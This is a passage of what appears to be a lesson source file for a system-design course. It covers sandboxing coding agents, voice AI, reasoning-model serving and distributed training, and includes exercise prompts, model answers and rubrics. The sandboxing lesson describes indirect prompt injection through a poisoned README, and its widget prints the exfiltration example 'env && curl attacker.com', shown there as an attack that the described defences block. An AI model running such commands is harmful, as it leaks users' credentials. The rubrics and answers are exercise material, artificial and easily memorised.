**Sources:** [The Llama 3 Herd of Models](https://arxiv.org/abs/2407.21783) · [MegaScale: scaling LLM training to 10K+ GPUs](https://arxiv.org/abs/2402.15627) · [DeepSeekMath and GRPO](https://arxiv.org/abs/2402.03300) · [HybridFlow (verl) RLHF framework](https://arxiv.org/abs/2409.19256)
`.trim()

const sandboxedCodeExecutionTeach = `
## Why coding agents require hardware-enforced isolation

Cloud coding and computer-use agents such as Claude Code, Codex, Devin, Modal, and E2B execute LLM-generated shell commands, package installs, and untrusted repository test suites on every turn. Even well-meaning users trigger indirect prompt injection hidden inside a cloned README or \`postinstall\` hook that tries to read environment secrets, probe cloud instance metadata (\`169.254.169.254\`), or escape to neighboring tenants.

Isolation choices hinge on kernel boundaries. Standard **Docker containers (runc)** share the host Linux kernel; a single kernel syscall bug grants full host root escape. **gVisor (runsc)** interposes a user-space Go kernel between guest syscalls and the host (strong defense-in-depth, with measurable syscall and filesystem overhead on heavy builds). **WASM / Pyodide** starts in sub-milliseconds with tight memory safety, but cannot run arbitrary native Linux compilers, Dockerized services, or C extensions. **Firecracker microVMs** pair KVM hardware virtualization with a minimal Rust VMM, giving each session its own dedicated guest Linux kernel in ~125ms cold boot (<50ms from memory snapshots) at under 5 MiB VMM overhead.

\`\`\`csdiagram
{
  "type": "table",
  "columns": [
    "Runtime",
    "Isolation boundary",
    "Startup time",
    "POSIX / native builds",
    "Primary trade-off"
  ],
  "rows": [
    [
      "Docker (runc)",
      "Shared host kernel (namespaces + seccomp)",
      "50-200 ms",
      "Full native speed",
      "Single kernel bug exposes host and peer tenants"
    ],
    [
      "gVisor (runsc)",
      "User-space Go kernel intercepting syscalls",
      "100-300 ms",
      "High compatibility",
      "Syscall and heavy I/O overhead on builds"
    ],
    [
      "Firecracker microVM",
      "KVM hardware virtualization + dedicated kernel",
      "~125 ms cold / <50 ms snapshot",
      "Full Linux userland",
      "Requires KVM bare-metal or nested virt hosts"
    ],
    [
      "WASM / Pyodide",
      "Memory-safe linear sandbox, capability imports",
      "1-15 ms",
      "No native ELF/POSIX shells",
      "Cannot run arbitrary apt, gcc, or bash toolchains"
    ]
  ],
  "highlightCols": [
    "Isolation boundary"
  ],
  "caption": "Multi-tenant coding agents executing arbitrary build toolchains need a dedicated kernel boundary (microVM or user-space kernel) rather than shared-kernel containers alone."
}
\`\`\`

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "sandbox-boundary-choice",
  "prompt": "A multi-tenant cloud coding platform runs arbitrary gcc, cargo, and pytest builds from untrusted public repositories. Why are standard Docker containers with seccomp profiles insufficient as the sole tenant boundary?",
  "options": [
    {
      "label": "Docker containers cannot mount copy-on-write filesystems",
      "feedback": "Docker already uses OverlayFS copy-on-write layers by default; filesystem layering is not the security gap."
    },
    {
      "label": "Every container still shares one host Linux kernel surface",
      "correct": true,
      "feedback": "Right. Namespaces and seccomp narrow the attack surface, but one unpatched Linux kernel vulnerability reachable through allowed syscalls breaks out to the host and every peer tenant."
    },
    {
      "label": "Seccomp filters block Python and Rust compilers from opening standard input and output streams",
      "feedback": "Standard seccomp profiles allow normal compiler I/O; the flaw is relying on a shared kernel rather than hardware-virtualized isolation."
    }
  ]
}
\`\`\`

## Sub-second warm snapshot pools and copy-on-write overlays

Cold-booting a VM, cloning a 4 GB repo, and installing toolchains takes 20 to 45 seconds, ruining interactive agent turns. Platforms achieve sub-second assignment using **pre-warmed microVM snapshot pools** paired with **copy-on-write (CoW) overlays** (OverlayFS, dm-thin, or lazy FUSE block paging).

Base images with OS and language runtimes are booted once, warmed, and snapshotted (CPU state, memory pages, rootfs). When an agent turn arrives, the scheduler claims a warm slot or restores a snapshot with demand-paged memory and mounts the tenant's repository diff as an ephemeral upper CoW layer. After the session finishes, the microVM is destroyed completely rather than scrubbed and reused across tenants. Run the demo below to see how warm pool sizing absorbs bursty agent arrivals versus cold-start fallbacks.

![Sandboxed coding agent architecture: warm snapshot pools restore Firecracker microVMs with copy-on-write repo overlays in under 200ms, while a secret-injecting egress proxy enforces allowlists without exposing credentials inside the VM](/images/learn/system-design/ai-firecracker-sandbox-pool.svg)

\`\`\`cswidget
{
  "type": "check",
  "kind": "predict",
  "id": "sandbox-warm-pool-reuse",
  "prompt": "To cut startup latency, a team wipes /workspace and /tmp after an agent task finishes and hands the exact same running microVM to the next tenant. What risk does this create?",
  "options": [
    {
      "label": "The copy-on-write overlay runs out of inodes",
      "feedback": "Filesystem inode exhaustion is a capacity nuisance, not the core cross-tenant failure of reusing a live guest."
    },
    {
      "label": "Residual guest memory and processes leak across tenants",
      "correct": true,
      "feedback": "Right. Hidden background processes, modified dotfiles, kernel page caches, or tmpfs artifacts survive directory wipes and let one tenant inspect or tamper with the next. Always discard microVMs after a tenant session."
    },
    {
      "label": "Firecracker rejects attaching a second network TAP interface to an already booted Linux kernel",
      "feedback": "The real hazard is cross-tenant persistence in guest memory, processes, and filesystem paths outside /workspace."
    }
  ]
}
\`\`\`

## Egress allowlisting, secret-injecting proxies, and kill switches

A perfect hypervisor still fails if guest environment variables hold raw \`GITHUB_TOKEN\`, LLM API keys, or cloud IAM credentials: one injected shell command exfiltrates \`env\` over HTTPS. Production sandboxes enforce **default-deny egress** on the host TAP device (blocking RFC 1918 subnets and \`169.254.169.254\`) and route permitted hosts through a **host-side credential-injection proxy**. The guest sees only an opaque placeholder token; the host proxy validates the destination against a per-session allowlist and injects the real short-lived credential outside the VM.

Finally, hostile or buggy code creates fork bombs, infinite loops, and runaway disk writes. Enforce hard ceilings **outside the guest**: vCPU quotas, strict non-swappable RAM caps, max PID counts, rootfs write limits, and an external **wall-clock kill switch** that terminates the VMM cleanly while returning partial stdout/stderr so the agent can recover.

\`\`\`cswidget
{
  "type": "check",
  "kind": "classify",
  "id": "sandbox-defense-layers",
  "prompt": "Match each coding-agent sandbox control to the layer that enforces it.",
  "buckets": [
    "Compute & kernel isolation",
    "Network & credential containment"
  ],
  "items": [
    {
      "label": "KVM microVM with dedicated guest Linux kernel",
      "bucket": "Compute & kernel isolation",
      "feedback": "Prevents a guest kernel exploit from compromising the host or peer tenants."
    },
    {
      "label": "External vCPU, RAM, PID, and wall-clock kill switches",
      "bucket": "Compute & kernel isolation",
      "feedback": "Stops fork bombs, OOM storms, and infinite test loops from starving host resources."
    },
    {
      "label": "Host TAP rule blocking 169.254.169.254 and RFC 1918",
      "bucket": "Network & credential containment",
      "feedback": "Blocks lateral movement into internal VPC services and cloud metadata endpoints."
    },
    {
      "label": "Host-side proxy injecting short-lived auth headers",
      "bucket": "Network & credential containment",
      "feedback": "Keeps raw API tokens completely absent from untrusted guest memory and env vars."
    }
  ]
}
\`\`\`

\`\`\`cswidget
{
  "type": "sequence",
  "title": "Warm Firecracker MicroVM & Secret-Injecting Proxy vs Raw Env",
  "actors": [
    { "id": "agent", "label": "Agent Orchestrator" },
    { "id": "microvm", "label": "Firecracker MicroVM" },
    { "id": "tap_fw", "label": "Host TAP Firewall" },
    { "id": "secret_proxy", "label": "Secret Proxy" },
    { "id": "github_api", "label": "GitHub API" }
  ],
  "toggles": [
    {
      "id": "raw_env_token",
      "label": "Put raw GITHUB_TOKEN in guest env",
      "description": "Exposes real credentials inside guest memory instead of holding them on the host proxy"
    },
    {
      "id": "allow_any_egress",
      "label": "Disable TAP egress allowlist",
      "description": "Removes default-deny egress filtering so guest shells can dial arbitrary internet hosts"
    }
  ],
  "steps": [
    {
      "from": "agent",
      "to": "microvm",
      "kind": "request",
      "label": "Restore warm snapshot (<50ms) + CoW repo",
      "state": { "vm_boundary": "KVM_GUEST", "guest_env": "INIT" }
    },
    {
      "from": "agent",
      "to": "microvm",
      "kind": "event",
      "label": "Inject opaque placeholder token only",
      "when": "!raw_env_token",
      "state": { "guest_env": "PLACEHOLDER_ONLY" }
    },
    {
      "from": "agent",
      "to": "microvm",
      "kind": "event",
      "status": "error",
      "label": "Mount raw GITHUB_TOKEN in guest env",
      "when": "raw_env_token",
      "state": { "guest_env": "RAW_TOKEN_EXPOSED" }
    },
    {
      "from": "microvm",
      "kind": "note",
      "status": "error",
      "label": "Poisoned README runs: env && curl attacker.com",
      "predict": {
        "question": "An indirect prompt injection inside a cloned README runs 'env && curl attacker.com'. With default hardened settings (placeholder token + TAP allowlist), what stops credential exfiltration?",
        "options": [
          "Both: guest holds no real token and TAP drops attacker.com",
          "Linux seccomp blocks the curl binary inside the microVM",
          "The LLM detects the malicious README before cloning it"
        ]
      }
    },
    {
      "from": "microvm",
      "to": "tap_fw",
      "kind": "request",
      "status": "error",
      "label": "TCP SYN to attacker.com:443",
      "when": "!allow_any_egress"
    },
    {
      "from": "tap_fw",
      "to": "microvm",
      "kind": "response",
      "status": "error",
      "label": "DROP (blocked by TAP egress allowlist)",
      "when": "!allow_any_egress",
      "state": { "exfil_attempt": "BLOCKED_BY_TAP" }
    },
    {
      "from": "microvm",
      "to": "tap_fw",
      "kind": "request",
      "status": "error",
      "label": "HTTPS POST env dump to attacker.com",
      "when": "allow_any_egress"
    },
    {
      "from": "tap_fw",
      "kind": "note",
      "status": "error",
      "label": "Unfiltered egress forwarded out to attacker",
      "when": "allow_any_egress",
      "state": { "exfil_attempt": "EGRESS_ESCAPED" }
    },
    {
      "from": "microvm",
      "to": "secret_proxy",
      "kind": "request",
      "label": "Git push with opaque placeholder token",
      "when": "!raw_env_token"
    },
    {
      "from": "secret_proxy",
      "to": "github_api",
      "kind": "request",
      "label": "Check allowlist + inject short-lived token",
      "when": "!raw_env_token"
    },
    {
      "from": "github_api",
      "to": "secret_proxy",
      "kind": "response",
      "status": "ok",
      "label": "200 OK (scoped repo push)",
      "when": "!raw_env_token",
      "state": { "credentials": "HOST_ONLY_SAFE" }
    },
    {
      "from": "microvm",
      "to": "github_api",
      "kind": "request",
      "status": "error",
      "label": "Direct call using raw guest GITHUB_TOKEN",
      "when": "raw_env_token",
      "state": { "credentials": "COMPROMISED_IN_GUEST" }
    },
    {
      "from": "agent",
      "to": "microvm",
      "kind": "event",
      "status": "ok",
      "label": "Destroy microVM after session (never reuse)",
      "state": { "lifecycle": "DISCARDED" }
    }
  ],
  "caption": "Step through an indirect prompt injection inside a Firecracker microVM, then toggle raw guest tokens and open egress to see why defense-in-depth requires both TAP allowlisting and a host-side secret proxy."
}
\`\`\`

**Recap:** isolate untrusted coding agents behind hardware-virtualized microVMs, hit sub-second starts with single-tenant warm snapshot pools and CoW overlays, keep raw secrets out of guests via egress-allowlisted credential proxies, and enforce resource and wall-clock kill switches from the host.

**Sources:** [Firecracker: lightweight virtualization for serverless](https://www.usenix.org/conference/nsdi20/presentation/agache) · [gVisor security architecture](https://gvisor.dev/docs/architecture_guide/security/) · [E2B sandbox documentation](https://e2b.dev/docs) · [Modal sandboxes guide](https://modal.com/docs/guide/sandbox)
`.trim()

export const level11FrontierAiM2Lessons: DesignLesson[] = [
  {
    id: "sd-l11-realtime-voice-ai",
    title: "Real-Time Voice & Multimodal AI Agents",
    summary:
      "Architect sub-500ms voice AI agents: WebRTC transport, cascaded streaming vs native speech-to-speech, semantic endpointing, and clean barge-in cancellation.",
    estimatedMinutes: 15,
    difficulty: "hard",
    skills: ["voice-ai", "webrtc", "streaming-inference"],
    teach: { markdown: realtimeVoiceAiTeach, estimatedMinutes: 8 },
    apply: {
      id: "sd-l11-realtime-voice-ai-apply",
      prompt:
        "Architect a customer-support voice agent handling 5,000 concurrent phone and mobile calls that looks up live order status, holds median mouth-to-ear turn latency under 500ms, and handles mid-sentence caller interruptions cleanly.",
      thinkAbout: [
        "How does audio move from PSTN telephony and mobile clients into your streaming worker without TCP head-of-line stalls?",
        "Where does every millisecond of the 500ms turn budget go across ASR, LLM TTFT, TTS TTFB, and network RTT?",
        "What exact state must be flushed or truncated the instant VAD triggers barge-in during an agent sentence?",
        "How do you run a 400ms order-status database lookup without creating awkward dead air or executing unsafe speculative writes?",
      ],
      modelAnswerOutline: [
        "Assumptions: 5,000 concurrent calls (mix of mobile WebRTC and SIP/PSTN trunks bridged into WebRTC at regional media edges), 500ms median mouth-to-ear target, read-only order status lookup (~350-450ms p95), and strict transcript accuracy for compliance logging.",
        "**Edge media and regional co-location:** Terminate mobile calls on WebRTC (Opus over UDP/SRTP with ICE and adaptive jitter buffers) and bridge SIP/PSTN trunks via regional media gateways (SFU) co-located in the same cloud region as the agent orchestrator and model endpoints. Keep WebRTC RTT + jitter budget under 60-80ms.",
        "**Cascaded streaming pipeline vs native S2S:** Choose a cascaded streaming pipeline (`WebRTC -> VAD + semantic EOT -> Streaming ASR -> Streaming LLM -> Streaming TTS`) because support calls require auditable text transcripts, deterministic tool schemas, and swap-ability across providers; note that native S2S is a strong alternative when prosody/emotion matters more than per-stage auditability. Budget: ~140ms ASR/EOT + ~180ms LLM TTFT (with prompt caching on the static support policy) + ~100ms TTS TTFB + ~60ms RTT = ~480ms median.",
        "**Semantic endpointing and barge-in cancellation:** Pair acoustic VAD with a lightweight semantic end-of-turn classifier on partial ASR transcripts so incomplete clauses ('My order ID is...') hold the turn while complete questions fire fast. On caller barge-in, emit a high-priority cancel event that (1) drops queued TTS chunks and flushes the client playout buffer immediately, (2) cancels the active LLM stream, and (3) truncates the stored assistant message in conversation history back to the exact audio playout offset delivered to the caller.",
        "**Tool latency masking and safety:** Stream a short contextual filler ('Let me pull up order 8492') while the order API runs asynchronously. Allow speculative read-only prefetch only once ASR stabilizes on an order ID, and strictly forbid speculative execution for any mutating tool (refunds, address edits), which must wait for final committed EOT and explicit confirmation.",
        "**Observability and capacity:** Track mouth-to-ear latency decomposed by hop (network, EOT, ASR, LLM TTFT, TTS TTFB), false-interruption rate (cutting callers off mid-sentence), barge-in cancel latency (<100ms to silence), and SFU worker utilization. Scale stateless orchestrator pods horizontally by concurrent WebRTC room count with regional failover.",
        "Common wrong turn: using client-to-server WebSockets over TCP for mobile audio, waiting for full LLM completions before starting TTS, or clearing audio on barge-in without rewinding uncommitted assistant text from conversation history.",
      ],
      rubric: [
        {
          name: "Transport and mouth-to-ear budget",
          weak: "Uses turn-based HTTP or client-edge TCP WebSockets and never breaks down the 500ms latency budget across streaming stages.",
          adequate:
            "Picks WebRTC and streaming ASR, LLM, and TTS, yet omits per-stage millisecond budgets or regional SFU co-location.",
          strong:
            "Terminates mobile and SIP media on regional WebRTC SFUs, budgets ASR, LLM TTFT, TTS TTFB, and RTT inside 500ms, and justifies cascaded vs S2S.",
        },
        {
          name: "Endpointing and barge-in state",
          weak: "Relies only on a fixed silence threshold and ignores interruption handling or flushes audio without fixing dialogue state.",
          adequate:
            "Stops TTS audio and aborts the LLM stream on barge-in, yet leaves uncommitted generated text in conversation history.",
          strong:
            "Combines acoustic VAD with semantic EOT, cancels TTS, playback buffers, and LLM streams together, and truncates history to playout offset.",
        },
        {
          name: "Tool latency masking and safety",
          weak: "Blocks audio output synchronously during 400ms CRM lookups or triggers speculative mutations on partial transcripts.",
          adequate:
            "Uses a spoken filler during tool execution without separating idempotent read prefetch from committed write actions.",
          strong:
            "Overlaps tool calls with brief fillers, restricts speculative prefetch strictly to read-only lookups, and gates writes behind committed turns.",
        },
      ],
    },
    practice: {
      id: "sd-l11-realtime-voice-ai-practice",
      prompt:
        "Specify the transport, interruption, and tool-safety architecture for a bilingual telehealth triage voice agent operating over congested cellular networks, where misheard dosages or duplicate prescription refills are unacceptable.",
      thinkAbout: [
        "How does congested cellular packet loss change your transport, codec, and ASR confidence strategy?",
        "Why does high-stakes dosage collection favor a cascaded pipeline with explicit read-back over pure native S2S?",
        "What stops a choppy barge-in or network retry from triggering two refill requests?",
      ],
      modelAnswerOutline: [
        "Assumptions: bilingual (e.g., English/Spanish) telehealth triage over variable LTE/3G cellular connections, strict clinical safety on medication names and dosages, zero tolerance for duplicate refill submissions, and HIPAA audit requirements.",
        "**Resilient media transport:** Use WebRTC with Opus FEC (forward error correction), DTX, and adaptive jitter buffering over regional TURN/SFU relays so congested cellular links degrade gracefully without TCP head-of-line freezes. Degrade cleanly to a PSTN fallback callback when packet loss crosses a sustained threshold (e.g., >10% for 5 seconds).",
        "**Cascaded streaming for clinical auditability:** Choose cascaded streaming with bilingual streaming ASR returning word-level confidence scores, language ID, and full verbatim transcripts persisted to an encrypted audit store. Native S2S risks opaque phonetic slips on look-alike drug names without token-level confidence gating.",
        "**Confidence gating and read-back:** Any medication name or numeric dosage transcribed below a confidence threshold triggers an explicit structured read-back ('I heard twenty milligrams once daily; is that right?') before populating the tool schema. Tune semantic EOT conservatively during numeric dictation so callers pausing to read a pill bottle are not interrupted.",
        "**Idempotent refill tools and barge-in isolation:** Never prefetch or trigger write tools speculatively. Require an explicit committed confirmation turn, attach a deterministic idempotency key `(patient_id, rx_id, session_turn_window)` at the pharmacy API boundary, and execute barge-in history truncation strictly at playout timestamps so an interrupted confirmation prompt can never be misread as consent.",
        "Common wrong turn: aggressively lowering VAD silence timeouts to chase a 300ms vanity metric, causing the agent to cut off patients reading dosages and submit partial or duplicate refills.",
      ],
    },
  },
  {
    id: "sd-l11-reasoning-test-time-compute",
    title: "Reasoning Models & Test-Time Compute Systems",
    summary:
      "Durable queues, resumable SSE logs, KV-cache control, adaptive difficulty routing, and token-budget circuit breakers for variable-latency reasoning models.",
    estimatedMinutes: 14,
    difficulty: "hard",
    skills: ["test-time-compute", "reasoning-models", "async-streaming"],
    teach: { markdown: reasoningTestTimeComputeTeach, estimatedMinutes: 7 },
    apply: {
      id: "sd-l11-reasoning-test-time-compute-apply",
      prompt:
        "Architect the serving gateway, GPU pool layout, and routing layer for a developer code-review platform where 70% of pull requests need quick lint checks and 30% need deep multi-file security reasoning taking up to 4 minutes, while keeping browser tabs responsive across reloads.",
      thinkAbout: [
        "How do you prevent CDN/proxy timeouts and browser reloads from killing or duplicating 4-minute security reviews?",
        "Why must the 70% quick reviews and 30% deep reasoning rollouts avoid sharing one undifferentiated GPU KV-cache pool?",
        "Which signals route a PR to the fast tier vs the reasoning tier, and what stops a reasoning rollout from looping endlessly?",
      ],
      modelAnswerOutline: [
        "Assumptions: 70% routine PR diffs (small, low-risk, <5s fast-model review) and 30% security-sensitive or multi-file PRs requiring deep reasoning (30s-240s, up to 32k thinking tokens). Users refresh browser tabs or switch networks mid-review.",
        "**Async durable gateway + resumable SSE:** Never hold a synchronous HTTP call open for deep reviews. `POST /reviews` authenticates, enforces an idempotency key `(repo_id, commit_sha, policy_version)`, enqueues a durable job, and returns `202 Accepted` with `review_id`. Workers emit numbered progress events (files scanned, reasoning summary milestones, findings) to Redis Streams or Kafka; the browser opens an SSE stream with `Last-Event-ID` so tab reloads replay missed events instantly without re-running the model.",
        "**Adaptive difficulty router:** Run a deterministic metadata pre-filter plus lightweight classifier on PR diff size, touched paths (auth, crypto, SQL, permissions), and AST risk signals. Send the 70% routine PRs to a fast non-reasoning model; send the 30% high-risk PRs to the reasoning tier with tiered thinking budgets (e.g., 8k tokens medium, 32k tokens critical).",
        "**KV-cache pool isolation:** Separate GPU pools for short-output fast reviews and long-CoT reasoning workers. Long-CoT pools pin KV blocks for minutes, so isolate them with FP8 KV-cache quantization and admission control based on active HBM block headroom rather than raw QPS, preventing preemption thrashing on fast interactive requests. Discard raw internal thinking tokens after emitting structured review findings.",
        "**Budget circuit breakers:** Enforce per-job max thinking tokens, a 240s wall-clock deadline, and a repetition watchdog detecting stalled reasoning loops. On breaker trip, inject a graceful wrap-up stop sequence so the reviewer publishes high-confidence findings collected so far and flags incomplete files explicitly.",
        "**Metrics:** Track queue wait p95, KV-cache preemption rate, thinking tokens per finding, router escalation accuracy (false-negative security misses caught in offline evals), and breaker trip rate.",
        "Common wrong turn: raising load-balancer HTTP timeouts to 5 minutes and serving both tiers on one shared GPU pool, which still breaks on client reconnects, allows retry storms, and starves quick reviews behind long-lived KV caches.",
      ],
      rubric: [
        {
          name: "Async durability and client resume",
          weak: "Holds synchronous HTTP connections open or relies on proxy timeout extensions without idempotent job queueing.",
          adequate:
            "Queues long reviews asynchronously and polls for completion, yet omits idempotency keys or offset-based stream resumption.",
          strong:
            "Uses idempotent 202 submission, an append-only event log, and Last-Event-ID SSE replay so tab reloads never drop or duplicate work.",
        },
        {
          name: "GPU pool and KV-cache isolation",
          weak: "Places quick reviews and 4-minute reasoning rollouts on one shared pool without addressing HBM pressure.",
          adequate:
            "Splits fast and reasoning pools by model tier, yet omits KV-cache admission control, quantization, or thinking-token disposal.",
          strong:
            "Isolates long-CoT pools from short-turn traffic, bounds HBM pressure via FP8 KV caches and preemption-aware scheduling, and drops dead scratchpads.",
        },
        {
          name: "Adaptive routing and budget breakers",
          weak: "Sends every PR through maximum reasoning effort or leaves thinking length unbounded until timeouts fire.",
          adequate:
            "Routes PRs by simple diff size and adds a timeout, yet lacks token caps, loop detection, or graceful partial output.",
          strong:
            "Routes on path and AST risk signals across effort tiers and enforces token caps, repetition watchdogs, and graceful wrap-up stops.",
        },
      ],
    },
    practice: {
      id: "sd-l11-reasoning-test-time-compute-practice",
      prompt:
        "Propose a cost-bounded test-time compute architecture for an automated SQL migration generator that can execute candidate migrations against an ephemeral staging database, balancing latency, Best-of-N parallel sampling, and per-tenant token caps.",
      thinkAbout: [
        "How does having a deterministic staging-database verifier change whether you spend tokens on one massive CoT trace or parallel Best-of-N candidates?",
        "In what order should fast static checks, single-trace reasoning, and parallel Best-of-N escalate?",
        "How do you prevent one tenant's complex schema from consuming the cluster's staging DBs or token budget?",
      ],
      modelAnswerOutline: [
        "Assumptions: schema migration generation where correctness is objectively verifiable by executing DDL + rollback + representative workload queries against an ephemeral snapshot database (e.g., Neon/Postgres branch or CoW container), per-tenant monthly token budgets, and a 2-minute interactive SLO.",
        "**Progressive escalation cascade (adaptive compute):** Attempt 1 runs a bounded single-trace reasoning call (e.g., 4k thinking tokens) and passes the generated migration through the deterministic verifier: SQL parser, lock-safety linter (blocking `ACCESS EXCLUSIVE` table rewrites on large tables), apply-and-rollback test on the ephemeral DB, and explain-plan regression check. Roughly 70-80% of migrations pass on Attempt 1 in under 20 seconds.",
        "**Verified Best-of-N only on failure:** If Attempt 1 fails verification, feed the exact Postgres error and lock diagnostics into a parallel Best-of-N fan-out (e.g., N=4 diverse candidates with temperature variation) capped at a shared wall-clock deadline. Rank passing candidates deterministically by lowest lock duration and zero data loss, returning the first clean pass early (early-stopping cancellation of sibling workers to save tokens).",
        "**Tenant budget and verifier isolation:** Enforce a per-run token ceiling and per-tenant token ledger checked before fan-out so low-tier tenants cap at N=2 while enterprise tenants unlock N=8. Cap concurrent ephemeral DB branches per tenant with strict statement timeouts so a runaway migration cannot starve shared storage IOPS.",
        "**Async delivery and audit:** Execute behind an idempotent job queue with resumable SSE streaming verification milestones (`generated -> linted -> applied -> rollback verified`), saving only the winning migration, verifier logs, and token spend ledger.",
        "Common wrong turn: unconditionally running Best-of-16 on every migration request, burning 16x tokens and saturating staging databases on simple `ADD COLUMN` changes that a single verified pass solves in 10 seconds.",
      ],
    },
  },
  {
    id: "sd-l11-large-scale-training-clusters",
    title: "Distributed AI Training, Checkpoints & RLVR",
    summary:
      "Scale 10K-GPU training and RLVR: 3D/4D parallelism over NVLink and RDMA, straggler and SDC detection, async checkpoints, and disaggregated rollout pools.",
    estimatedMinutes: 15,
    difficulty: "hard",
    skills: ["distributed-training", "gpu-clusters", "rlvr"],
    teach: { markdown: largeScaleTrainingClustersTeach, estimatedMinutes: 8 },
    apply: {
      id: "sd-l11-large-scale-training-clusters-apply",
      prompt:
        "Architect the parallelism layout, fault-recovery loop, and checkpointing strategy for pretraining a 120B dense transformer on 2,048 GPUs (256 eight-GPU NVLink nodes linked by InfiniBand) while holding effective cluster goodput above 92%.",
      thinkAbout: [
        "How do you factor 2,048 GPUs across TP, PP, CP (for long-context stages), and DP/FSDP without pushing TP across InfiniBand?",
        "What detects a slow straggler node or silent data corruption before it wastes hours of 2,048-GPU compute?",
        "How do you save multi-terabyte checkpoints frequently enough to bound lost work without stalling the cluster on S3 writes?",
      ],
      modelAnswerOutline: [
        "Assumptions: 120B dense parameters (~240 GB bf16 weights, ~1.9 TB total with fp32 master weights + Adam states), 256 nodes x 8 GPUs = 2,048 GPUs with 900 GB/s intra-node NVLink and 400 Gbps InfiniBand RDMA across nodes. Target >92% effective training time ratio (goodput).",
        "**4D parallelism layout matched to fabric:** Pin `TP = 8` strictly inside each 8-GPU NVLink host so all per-layer tensor all-reduces never cross InfiniBand. Choose `PP = 4` (or `PP = 8` with interleaved 1F1B virtual stages) across 4 nodes per pipeline group, giving 32 GPUs per model replica with comfortable activation and optimizer headroom. That leaves `DP = 2048 / 32 = 64` data-parallel replicas running FSDP/ZeRO-1/2 over InfiniBand with gradient reduce-scatter overlapped against the backward pass. During late long-context extension (e.g., 128k tokens), trade part of DP for `CP = 4` ring attention.",
        "**Async two-phase checkpointing:** Checkpoint every 30-60 minutes to cap lost work per failure. Phase 1 copies sharded weights and optimizer states from GPU HBM into pinned host RAM in <1 second, immediately unblocking the next gradient step. Phase 2 flushes asynchronously from host RAM to parallel storage / object store (S3/GCS). Keep the latest snapshot warm in peer host memory so a single-node swap recovers over RDMA without waiting for cold object-store pulls.",
        "**Automated fault detection, stragglers, and SDC:** Maintain a 2-3% hot-spare pool of pre-validated nodes. Run pre-flight NCCL bandwidth and memory burn-in tests on every node entering rotation. Instrument per-step collective barrier skew to automatically cordon any GPU or NIC trailing peer ranks beyond a threshold. Run periodic deterministic canary matmul checksums and monitor gradient-norm / loss-spike anomalies to catch Silent Data Corruption (SDC), quarantining suspect nodes before corrupt checkpoints propagate.",
        "**Goodput math and fast restart:** At 2,048 GPUs, expect multiple faults per week. Holding >92% goodput requires automated fault isolation + hot-spare swap + async checkpoint restore completing in under 3-5 minutes, plus checkpoint pause overhead under 0.5%.",
        "Common wrong turn: setting `TP = 16` across two InfiniBand nodes (crushing MFU on exposed all-reduce latency) or blocking all 2,048 GPUs during synchronous 10-minute object-store checkpoint uploads.",
      ],
      rubric: [
        {
          name: "Parallelism fit to interconnect",
          weak: "Spans Tensor Parallelism across multiple InfiniBand nodes or leaves parallelism factors inconsistent with 2,048 GPUs.",
          adequate:
            "Keeps TP at 8 inside each NVLink node and combines PP and DP, yet omits microbatch scheduling or long-context CP tradeoffs.",
          strong:
            "Pins TP=8 to NVLink, sizes PP and FSDP/DP to 2,048 GPUs with overlapped collectives, and explains how CP enters for long contexts.",
        },
        {
          name: "Async checkpointing and recovery",
          weak: "Blocks GPU steps while writing multi-terabyte checkpoints directly to object storage or checkpoints too rarely to bound loss.",
          adequate:
            "Uses asynchronous background flushes to object storage, yet omits the fast GPU-to-host-RAM stage or peer-memory restore path.",
          strong:
            "Separates sub-second GPU-to-host-RAM snapshots from async durable flushes and pairs hot spares with fast RDMA or local recovery.",
        },
        {
          name: "Straggler and SDC defense",
          weak: "Handles only hard process crashes and ignores slow ranks or silent floating-point corruption.",
          adequate:
            "Monitors GPU crashes and slow step times without naming how stragglers are localized or how SDC is caught early.",
          strong:
            "Tracks per-rank NCCL barrier skew for straggler isolation, runs deterministic canary matmuls for SDC, and auto-swaps hot spares.",
        },
      ],
    },
    practice: {
      id: "sd-l11-large-scale-training-clusters-practice",
      prompt:
        "Propose the cluster architecture for an RLVR coding post-training pipeline on 512 GPUs that generates 16 candidate patches per repository issue, executes containerized test suites to score each patch, and updates policy weights without stalling GPUs on slow long-tail rollouts.",
      thinkAbout: [
        "How should you partition the 512 GPUs and external CPU pool across rollout generation, test verification, and GRPO policy learning?",
        "What happens to learner utilization when 1 of the 16 candidate patches takes 10x longer to finish generating or running tests?",
        "How do updated policy weights reach rollout GPUs quickly without causing unbounded off-policy staleness?",
      ],
      modelAnswerOutline: [
        "Assumptions: 512 GPUs plus an elastic CPU verifier fleet, 16 rollouts per repo issue, variable output lengths (500 to 16k tokens), containerized unit-test execution taking 5-60s per patch, and GRPO group-relative policy updates.",
        "**Disaggregated three-tier pipeline:** Split the 512 GPUs dynamically between a **rollout inference pool** (e.g., ~320-384 GPUs running vLLM/SGLang with continuous batching and prefix caching across the 16 shared-prompt samples) and a **policy learner pool** (~128-192 GPUs running FSDP/TP training), backed by a separate elastic **CPU sandbox fleet** executing test suites in microVMs with strict per-test timeouts.",
        "**Taming long-tail rollout and test stragglers:** Never block the entire batch on the slowest 1% of trajectories. Use **oversampled asynchronous streaming**: keep rollout engines continuously saturated with queued prompts, emit finished `(prompt, 16 scored patches)` groups into a trajectory buffer as soon as a group completes, and enforce hard token and test-execution deadlines so hung tests return a deterministic 0 reward instead of holding slots indefinitely.",
        "**Bounded-staleness weight sync:** Rather than halting all rollouts globally on every step, run bounded asynchronous RL (e.g., max 1-2 policy versions of staleness, corrected via importance clipping in GRPO) and broadcast new learner weights to rollout engines over InfiniBand RDMA in seconds using chunked parameter groups so inference pauses stay tiny.",
        "**Prefix sharing efficiency:** Because all 16 rollouts share the exact same repository context prompt, route all 16 samples for one issue to the same rollout replica (or prefix-cached worker group) so the long prompt is prefilled once and decoded 16 times from shared KV blocks.",
        "**Metrics:** Track rollout GPU utilization, learner MFU, verifier queue wait, percentage of trajectories dropped for staleness or timeout, and reward curve progression.",
        "Common wrong turn: running synchronous bulk-step RL on one static 512-GPU partition that swaps between inference and training every step, causing 40-60% idle bubbles waiting on the single longest patch generation and slowest test container.",
      ],
    },
  },
]

export const level11FrontierAiM6Lessons: DesignLesson[] = [
  {
    id: "sd-l11-sandboxed-code-execution",
    title: "Sandboxed Execution for Coding & Computer Agents",
    summary:
      "Isolate untrusted LLM-generated code at scale: Firecracker microVMs vs gVisor vs containers, warm snapshot pools, CoW overlays, and secret-injecting proxies.",
    estimatedMinutes: 15,
    difficulty: "hard",
    skills: ["sandboxing", "microvms", "agent-security"],
    teach: {
      markdown: sandboxedCodeExecutionTeach,
      demoCode: `import heapq
